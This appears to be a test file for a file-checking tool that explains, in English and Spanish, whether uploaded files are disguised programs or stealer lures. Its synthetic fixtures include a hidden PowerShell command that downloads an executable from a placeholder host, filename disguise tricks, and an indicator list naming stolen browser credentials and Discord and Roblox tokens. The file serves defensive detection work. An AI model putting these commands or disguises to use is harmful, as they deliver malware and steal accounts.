// /check from file to words: analyze() (web/src/check/analyze.js) on SYNTHETIC files, then the summary a 14-year-old
// reads (summary.js, text.js) in English and Spanish. The headline names what the file really is and ends by pointing
// at part 2 when it is dangerous; signs are indicators, never a verdict.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { analyze, bytesReader } from '../web/src/check/analyze.js';
import { summarize, typeLabel } from '../web/src/check/summary.js';
import { T, size } from '../web/src/check/text.js';
import { TYPES } from '../web/src/check/magic.js';
import { ascii, concat, lnk, lockedZipWithExe, noise, ole, paddedProgram, pe, rar5, sevenZip, stealerLike, zip } from '../web/src/check/synth.js';

const check = async (bytes: Uint8Array, name: string, options: { maxBytes?: number } = {}) => {
  const report = await analyze(bytesReader(bytes), { name, ...options });
  return { report, sum: summarize(report) };
};
const ids = (list: { id: string }[]) => list.map((s) => s.id);

test('the classic lure: a Windows program inside a locked ZIP', async () => {
  const { report, sum } = await check(lockedZipWithExe(), 'FortniteCheat_v2.zip');
  assert.equal(report.kind, 'archive');
  assert.equal(sum.level, 'danger');
  assert.equal(sum.headline.en, "This is a Windows program inside a locked ZIP. That is how account-stealing programs travel. Don’t open it; if you did, go to part 2.");
  assert.equal(sum.headline.es, T.headlines.lockedProgram.es('ZIP'));
  assert.deepEqual(ids(sum.signs), ['locked', 'program-inside']);
  assert.match(report.sha256 ?? '', /^[0-9a-f]{64}$/);
});

test('a program with made-up stealer text, named cheat.pdf.exe', async () => {
  const { report, sum } = await check(stealerLike(), 'cheat.pdf.exe');
  assert.equal(sum.headline.en, T.headlines.disguisedProgram.en('pdf'));
  assert.deepEqual(ids(sum.signs), ['double-ext', 'program', 'indicators']);
  assert.deepEqual(ids(sum.notes), ['unsigned']);
  assert.deepEqual(ids(report.indicators), ['login-data', 'browser-key', 'cookies', 'browser-folders', 'discord-token', 'telegram-session', 'roblox-cookie', 'discord-webhook']);
  for (const i of report.indicators) assert.ok(T.indicators[i.id as keyof typeof T.indicators].en && T.indicators[i.id as keyof typeof T.indicators].es, i.id);
  // The same file with an honest name: the indicators lead.
  const plain = await check(stealerLike(), 'Loader.exe');
  assert.equal(plain.sum.headline.en, T.headlines.programStealer.en);
});

test('a program padded with zeros is called inflated', async () => {
  const { head, zeros } = paddedProgram(40 * 1024 * 1024);
  const { report, sum } = await check(concat(head, new Uint8Array(zeros)), 'FortniteLoader.exe');
  assert.equal(sum.headline.en, T.headlines.programInflated.en(size(report.size, 'en')));
  assert.equal(sum.headline.es, T.headlines.programInflated.es(size(report.size, 'es')));
  assert.ok(ids(sum.signs).includes('inflated'));
  // Too big to scan: the overlay's size from the headers still tells.
  const big = await check(concat(head, new Uint8Array(zeros)), 'FortniteLoader.exe', { maxBytes: 1024 * 1024 });
  assert.equal(big.report.tooBig, true);
  assert.equal(big.report.sha256, null);
  assert.ok(ids(big.sum.signs).includes('big-overlay'));
  assert.ok(ids(big.sum.notes).includes('too-big'));
  assert.equal(big.sum.headline.en, T.headlines.programInflated.en(size(big.report.size, 'en')));
});

test('a program is a program, whatever its name; a mild rename is only noted', async () => {
  const exe = await check(pe(), 'game.exe');
  assert.equal(exe.sum.headline.en, T.headlines.program.en);
  assert.equal(exe.sum.level, 'danger');
  const pdf = await check(pe(), 'Fortnite_Skins.pdf');
  assert.deepEqual(pdf.report.mismatch, { claimed: 'pdf', actual: 'pe', level: 'danger' });
  assert.equal(pdf.sum.headline.es, T.headlines.disguisedProgram.es('pdf'));
  const bat = await check(pe(), 'run.bat');
  assert.equal(bat.sum.headline.en, T.headlines.disguisedProgram.en('bat'));
  const rtlo = await check(pe(), 'Fortnite_Hack\u202Egpj.exe');
  assert.equal(rtlo.sum.headline.en, T.headlines.disguisedProgram.en('jpg'));
  assert.ok(ids(rtlo.sum.signs).includes('rtlo'));
  // A ZIP named like a picture: a warning; a PNG named .jpg: a note that it happens.
  const zipJpg = await check(zip([{ name: 'a.txt' }]), 'photo.jpg');
  assert.equal(zipJpg.report.mismatch?.level, 'warn');
  assert.equal(zipJpg.sum.headline.en, T.headlines.disguised.en('jpg', T.types.zip.en));
  const png = concat(Uint8Array.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), noise(500));
  const pngJpg = await check(png, 'photo.jpg');
  assert.equal(pngJpg.sum.headline.en, T.headlines.renamed.en('jpg', T.types.png.en));
  assert.equal(pngJpg.sum.signs.length, 0);
});

test('scripts: kind from the extension, their first lines shown with links unclickable', async () => {
  const text = ascii('@echo off\r\npowershell -w hidden -c "iwr https://example.invalid/x.exe -OutFile a.exe"\r\n');
  const { report, sum } = await check(text, 'Install.bat');
  assert.equal(report.kind, 'script');
  assert.equal(sum.headline.en, T.headlines.script.en);
  assert.deepEqual(ids(report.indicators), ['hidden-run']);
  assert.match(report.preview, /hxxps:\/\/example\[\.\]invalid/);
  assert.doesNotMatch(report.preview, /https:\/\//);
  assert.equal(typeLabel(report, 'en'), 'Script (.bat): text with commands');
});

test('a shortcut that starts PowerShell hidden, with a web address', async () => {
  const bytes = lnk({ target: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', args: `-w hidden -c "iwr https://example.invalid/a${' '.repeat(60)}"`, show: 7 });
  const { report, sum } = await check(bytes, 'Invoice.pdf.lnk');
  assert.equal(report.lnk?.runs[0], 'powershell');
  assert.equal(report.lnk?.padded, true);
  assert.equal(sum.headline.en, T.headlines.shortcutRuns.en('powershell'));
  assert.deepEqual(ids(sum.signs), ['double-ext', 'shortcut', 'shortcut-runs', 'shortcut-url', 'shortcut-minimized', 'shortcut-padded', 'indicators']);
  assert.deepEqual(ids(report.indicators), ['hidden-run']);
});

test('installers, disk images, other archives', async () => {
  const msi = await check(ole(), 'setup.msi');
  assert.equal(msi.report.ole?.kind, 'msi');
  assert.equal(msi.sum.headline.en, T.headlines.installer.en);
  const msiPdf = await check(ole(), 'manual.pdf');
  assert.equal(msiPdf.sum.headline.en, T.headlines.disguised.en('pdf', T.types.msi.en));
  const iso = new Uint8Array(0x9000);
  iso.set([0x43, 0x44, 0x30, 0x30, 0x31], 0x8001);
  assert.equal((await check(iso, 'game.iso')).sum.headline.en, T.headlines.disk.en);
  const rar = await check(rar5({ entries: [{ name: 'Loader.exe', encrypted: true }] }), 'cheat.rar');
  assert.equal(rar.sum.headline.en, T.headlines.lockedProgram.en('RAR'));
  const hidden = await check(sevenZip({ header: 'encoded-aes' }), 'cheat.7z');
  assert.equal(hidden.sum.headline.en, T.headlines.lockedHidden.en('7z'));
  assert.deepEqual(ids(hidden.sum.signs), ['names-hidden']);
  const packed = await check(sevenZip({ header: 'encoded' }), 'cheat.7z');
  assert.equal(packed.sum.headline.en, T.headlines.archiveUnreadable.en('7z'));
  const clean = await check(zip([{ name: 'readme.txt' }, { name: 'skin.png' }]), 'skins.zip');
  assert.equal(clean.sum.headline.en, T.headlines.archiveClean.en('ZIP', 2));
  assert.equal(clean.sum.level, 'ok');
  const runner = await check(zip([{ name: 'start.bat' }]), 'tool.zip');
  assert.equal(runner.sum.headline.en, T.headlines.archiveRunner.en('ZIP'));
});

test('a self-extracting program: its archive is listed', async () => {
  const { report, sum } = await check(zip([{ name: 'payload.exe' }], { prefix: pe(), relative: true }), 'setup.exe');
  assert.equal(report.sfx, true);
  assert.equal(report.archive.entries[0].name, 'payload.exe');
  assert.deepEqual(ids(sum.signs), ['program', 'program-inside', 'sfx']);
});

test('plain files: text, a document, an empty file, unknown bytes', async () => {
  const txt = await check(ascii('Synthetic notes.\n'), 'notes.txt');
  assert.equal(txt.sum.headline.en, T.headlines.text.en);
  assert.equal(txt.sum.level, 'ok');
  const pdf = await check(ascii('%PDF-1.7\n%synthetic\n'), 'homework.pdf');
  assert.equal(pdf.sum.headline.en, T.headlines.asNamed.en(T.types.pdf.en));
  const empty = await check(new Uint8Array(0), 'empty.exe');
  assert.equal(empty.sum.headline.en, T.headlines.empty.en);
  assert.equal(empty.report.sha256, 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855');
  const unknown = await check(concat(new Uint8Array([0]), noise(3000)), 'data.bin');
  assert.equal(unknown.sum.level, 'unknown');
  assert.equal(unknown.sum.headline.en, T.headlines.unknown.en);
});

test('every word of the page exists in English and Spanish', () => {
  const missing: string[] = [];
  const walk = (v: unknown, path: string) => {
    if (v && typeof v === 'object' && !Array.isArray(v) && 'en' in v && 'es' in v) {
      const both = v as { en: unknown; es: unknown };
      for (const l of ['en', 'es'] as const) {
        const x = both[l];
        const s = typeof x === 'function' ? x('X', 'Y', 'Z') : x;
        if (typeof s !== 'string' || !s.trim()) missing.push(`${path}.${l}`);
      }
      if (typeof both.en !== typeof both.es) missing.push(`${path} (en and es differ in kind)`);
      return;
    }
    if (Array.isArray(v)) v.forEach((x, i) => walk(x, `${path}[${i}]`));
    else if (v && typeof v === 'object') for (const [k, x] of Object.entries(v)) walk(x, `${path}.${k}`);
  };
  walk(T, 'T');
  assert.deepEqual(missing, []);
  // Every type the first bytes can give has a name.
  for (const id of Object.keys(TYPES)) assert.ok(T.types[id as keyof typeof T.types] || id === 'ole', id);
});

test('reports are plain data a worker can post (structured clone)', async () => {
  const { report } = await check(lockedZipWithExe(), 'x.zip');
  assert.deepEqual(structuredClone(report), report);
});
